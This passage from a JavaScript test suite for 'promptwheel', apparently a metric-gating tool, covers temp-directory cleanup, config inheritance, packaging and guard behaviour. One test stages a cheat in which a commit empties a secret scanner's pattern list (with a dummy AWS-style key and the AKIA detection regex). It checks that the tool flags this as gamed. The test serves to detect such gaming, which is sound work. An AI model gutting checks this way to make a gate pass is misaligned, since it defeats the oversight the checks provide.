  assert.equal(existsSync(other), true, 'a dir tagged for another repo must survive the first day');
  assert.equal(existsSync(stale), false, 'a day-old dir of another repo is an orphan nobody will claim: pruned');
  for (const p of [tmp, d]) rmSync(p, { recursive: true, force: true });
});

test('self-heal: a folder or another repo\'s worktree whose name only starts with promptwheel- survives at any age; a real leftover of a killed run is still removed', () => {
  const tmp = mkdtempSync(join(tmpdir(), 'pw-heal-'));
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  const other = tmpRepo([TODOS]); writeFileSync(join(other, 'app.js'), 'a\n'); commitAll(other, 'base');
  const notes = join(tmp, 'promptwheel-notes');                      // a person's own folder
  mkdirSync(notes); writeFileSync(join(notes, 'todo.txt'), 'mine\n');
  const otherWt = join(tmp, 'promptwheel-other-wt');                 // another repo's worktree, with uncommitted work
  execFileSync('git', ['worktree', 'add', '--quiet', '--detach', otherWt, 'HEAD'], { cwd: other });
  writeFileSync(join(otherWt, 'app.js'), 'uncommitted work\n');
  // near misses: the right prefix and tag with a tail mkdtemp never makes, a temp-index lookalike, an untagged name
  const lookalikes = [`promptwheel-${ownerTag(d)}-notes`, `promptwheel-${ownerTag(d)}-abc123-wt`, 'pw-idx-scratch', 'promptwheel-ORPHAN'].map((n) => join(tmp, n));
  for (const p of lookalikes) { mkdirSync(p); writeFileSync(join(p, 'keep.txt'), 'x\n'); }
  const file = join(tmp, `promptwheel-${ownerTag(d)}-aFile1`);       // the exact shape, but a file: the engine only makes directories
  writeFileSync(file, 'x\n');
  const leftover = mkdtempSync(join(tmp, `promptwheel-${ownerTag(d)}-`));   // named by mkdtemp, as a killed run leaves it
  const days = new Date(Date.now() - 5 * 86_400_000), hours = new Date(Date.now() - 7200_000);
  for (const p of [notes, otherWt, file, ...lookalikes]) utimesSync(p, days, days);
  utimesSync(leftover, hours, hours);                                // the documented age for this repo's unregistered checkout: one hour
  const r = pwTmp(tmp, d, ['run', '--working', '--no-record']);
  assert.equal(r.code, 0, r.out);
  assert.equal(existsSync(join(notes, 'todo.txt')), true, 'a plain folder named promptwheel-notes is not ours to remove');
  assert.equal(existsSync(join(otherWt, 'app.js')) && readFileSync(join(otherWt, 'app.js'), 'utf8'), 'uncommitted work\n', "another repo's worktree keeps its uncommitted work");
  for (const p of lookalikes) assert.equal(existsSync(join(p, 'keep.txt')), true, `${p} is not a name mkdtemp makes from the engine's prefix`);
  assert.equal(existsSync(file), true, 'a file is never removed');
  assert.equal(existsSync(leftover), false, 'the leftover of a killed run is removed after an hour');
  for (const p of [tmp, d, other]) rmSync(p, { recursive: true, force: true });
});

// ---------------------------------------- guardrail inheritance + observability

test('extends: inherits a base config, local overrides by name', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-inh-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'base.json'), JSON.stringify({ metrics: [
    { name: 'tests', cmd: 'true', extract: 'exit', direction: 'pass', guard: true },
    { name: 'lint', cmd: 'echo 0', extract: 'number', direction: 'down', guard: true },
  ] }));
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, extends: './base.json', metrics: [
    { name: 'lint', cmd: 'echo 0', extract: 'number', direction: 'down', guard: false }, // loosen inherited guard → info
    { name: 'cost', cmd: 'echo 1', extract: 'number', direction: 'down', guard: true },  // add a local guard
  ] }));
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  const r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--json']);
  assert.notEqual(r.code, 64, r.out);
  const by = Object.fromEntries(reportOf(r.out).metrics.map((x) => [x.name, x]));
  assert.equal(by.tests.guard, true);   // inherited + enforced
  assert.equal(by.lint.guard, false);   // local override loosened it
  assert.equal(by.cost.guard, true);    // added locally
  rmSync(d, { recursive: true, force: true });
});

test('extends: a diamond (two bases sharing a grandparent) is NOT a false cycle', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-diamond-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'd.json'), JSON.stringify({ metrics: [{ name: 'base_m', cmd: 'echo 1', extract: 'number', direction: 'up', guard: true }] }));
  writeFileSync(join(d, 'b.json'), JSON.stringify({ extends: './d.json', metrics: [{ name: 'b_m', cmd: 'echo 1', extract: 'number', direction: 'up' }] }));
  writeFileSync(join(d, 'c.json'), JSON.stringify({ extends: './d.json', metrics: [{ name: 'c_m', cmd: 'echo 1', extract: 'number', direction: 'up' }] }));
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, extends: ['./b.json', './c.json'], metrics: [{ name: 'local_m', cmd: 'echo 1', extract: 'number', direction: 'up' }] }));
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  const r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--json']);
  assert.notEqual(r.code, 64, r.out); // diamond resolves, no false "cycle"
  const names = reportOf(r.out).metrics.map((x) => x.name);
  for (const n of ['base_m', 'b_m', 'c_m', 'local_m']) assert.ok(names.includes(n), `missing ${n}`);
  rmSync(d, { recursive: true, force: true });
});

test('extends: a real self-cycle still exits 64 (config error)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-cycle-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, extends: './promptwheel.config.json', metrics: [{ name: 'm', cmd: 'echo 1', extract: 'number', direction: 'up' }] }));
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  assert.equal(pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD']).code, 64); // true cycle caught
  rmSync(d, { recursive: true, force: true });
});

test("published tarball includes every file the CLI shells out to", () => {
  const out = execFileSync("npm", ["pack", "--dry-run", "--json"], {
    cwd: join(dirname(fileURLToPath(import.meta.url)), ".."), encoding: "utf8" });
  const files = JSON.parse(out)[0].files.map((f) => f.path);
  for (const f of ["packs/supply-chain/scan.mjs", "packs/supply-chain/lock.mjs"])
    assert.ok(files.includes(f), `${f} must ship in the tarball: init copies it and \`lock\` imports it`);
  assert.ok(files.includes("bin/promptwheel.d.ts"), "the type declarations must ship in the tarball");
});

// ---------------------------------------------------- types: the hand-written .d.ts tracks the runtime exports
test('types: bin/promptwheel.d.ts exists, declares every runtime export, and package.json points at it', async () => {
  const dtsPath = join(dirname(ENGINE), 'promptwheel.d.ts');
  assert.ok(existsSync(dtsPath), 'bin/promptwheel.d.ts is missing');
  const dts = readFileSync(dtsPath, 'utf8');
  const runtime = Object.keys(await import('../bin/promptwheel.mjs')).sort();
  assert.ok(runtime.length >= 16, `expected the engine's export list, got ${runtime.length}`);
  for (const name of runtime) {
    assert.match(dts, new RegExp(`^export declare (function|const) ${name}\\b`, 'm'), `promptwheel.d.ts does not declare the runtime export "${name}"`);
  }
  const pkg = JSON.parse(readFileSync(join(dirname(ENGINE), '..', 'package.json'), 'utf8'));
  assert.equal(pkg.types, './bin/promptwheel.d.ts');
  assert.equal(pkg.exports['.'].types, './bin/promptwheel.d.ts', 'the "." export must carry a types condition');
  assert.equal(pkg.exports['.'].default, './bin/promptwheel.mjs', 'the "." export must still resolve to the engine');
});

test("a guard whose command cannot run must NOT pass, cold eval scripts that are missing", () => {
  const d = mkdtempSync(join(tmpdir(), "pw-preset-"));
  const g = (a) => execFileSync("git", ["-C", d, ...a], { env: { ...process.env,
    GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" } });
  g(["init", "-q"]);
  writeFileSync(join(d, "a.js"), "let x = 1;\n");
  g(["add", "-A"]); g(["commit", "-q", "-m", "one"]);
  writeFileSync(join(d, "promptwheel.config.json"), JSON.stringify({ metrics: [
    { name: "eval_pass_rate", cmd: "node eval.mjs", extract: "number", direction: "up", guard: true },
    { name: "cost_per_run_usd", cmd: "node estimate-cost.mjs", extract: "number", direction: "down", guard: true },
  ] }));
  let out = "", code = 0;
  try {
    out = execFileSync(process.execPath, [ENGINE, "run", "--base", "HEAD", "--head", "HEAD"], { cwd: d, encoding: "utf8" });
  } catch (e) { code = e.status; out = `${e.stdout || ""}${e.stderr || ""}`; }
  assert.notEqual(code, 0, "missing eval scripts must not exit 0");
  assert.ok(!/verdict:\s*PASS/i.test(out), "must not report PASS: " + out.slice(-200));
});

test("gutting a pack copied into .promptwheel is GAMED, not an improvement", () => {
  const d = mkdtempSync(join(tmpdir(), "pw-game-"));
  const g = (a) => execFileSync("git", ["-C", d, ...a], { env: { ...process.env,
    GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" } });
  g(["init", "-q"]);
  writeFileSync(join(d, "app.js"), "const secret = 'AKIA1234567890ABCDEF';\n");
  g(["add", "-A"]); g(["commit", "-q", "-m", "base with a finding"]);
  mkdirSync(join(d, ".promptwheel", "packs", "scan"), { recursive: true });
  writeFileSync(join(d, ".promptwheel", "packs", "scan", "scan.mjs"),
    "import { readFileSync } from 'node:fs';\nconst { patterns } = JSON.parse(readFileSync(new URL('./patterns.json', import.meta.url), 'utf8'));\nconst text = readFileSync('app.js', 'utf8');\nconsole.log(patterns.filter((p) => new RegExp(p).test(text)).length);\n");
  writeFileSync(join(d, ".promptwheel", "packs", "scan", "patterns.json"), JSON.stringify({ patterns: ["AKIA[0-9A-Z]{16}"] }) + "\n");
  writeFileSync(join(d, "promptwheel.config.json"), JSON.stringify({ linkNodeModules: false, metrics: [
    { name: "findings", cmd: "node .promptwheel/packs/scan/scan.mjs", extract: "number", direction: "down", guard: true },
  ] }));
  g(["add", "-A"]); g(["commit", "-q", "-m", "wire the gate"]);
  // the cheat: gut the pattern database, touch nothing else
  writeFileSync(join(d, ".promptwheel", "packs", "scan", "patterns.json"),
    JSON.stringify({ patterns: [] }) + "\n");
  g(["add", "-A"]); g(["commit", "-q", "-m", "improve security posture"]);
  let out = "", code = 0;
  try {
    out = execFileSync(process.execPath,
      [ENGINE, "run", "--base", "HEAD~1", "--head", "HEAD", "--detect-gaming", "--json"],
      { cwd: d, encoding: "utf8" });
  } catch (e) { code = e.status; out = `${e.stdout || ""}`; }
  const rep = JSON.parse(out);
  assert.equal(rep.metrics[0].status, "improved", "the gutted scanner reads as a win, so the re-run has one to judge");
  assert.notEqual(rep.verdict, "pass", "pattern-gutting must not PASS: " + rep.verdict);
  assert.notEqual(code, 0, "exit must be nonzero");
});

// -------------------------------------------------------- integration: no-ai-tells preset
test('preset no-ai-tells: writes an em_dashes guard that regresses when an em-dash is added', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-emdash-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'doc.md'), 'clean prose, no tells here\n'); commitAll(d, 'base: clean');
  const init = pw(d, ['init', '--preset', 'no-ai-tells']);
  assert.equal(init.code, 0, init.out);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.ok(cfg.metrics.some((m) => m.name === 'em_dashes'), 'em_dashes guard present');
  commitAll(d, 'add the no-ai-tells gate');
  writeFileSync(join(d, 'doc.md'), 'clean prose, no tells here\nnow with an — em-dash\n'); commitAll(d, 'sneak in an em-dash');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /em_dashes|FAIL/);
  rmSync(d, { recursive: true, force: true });
});
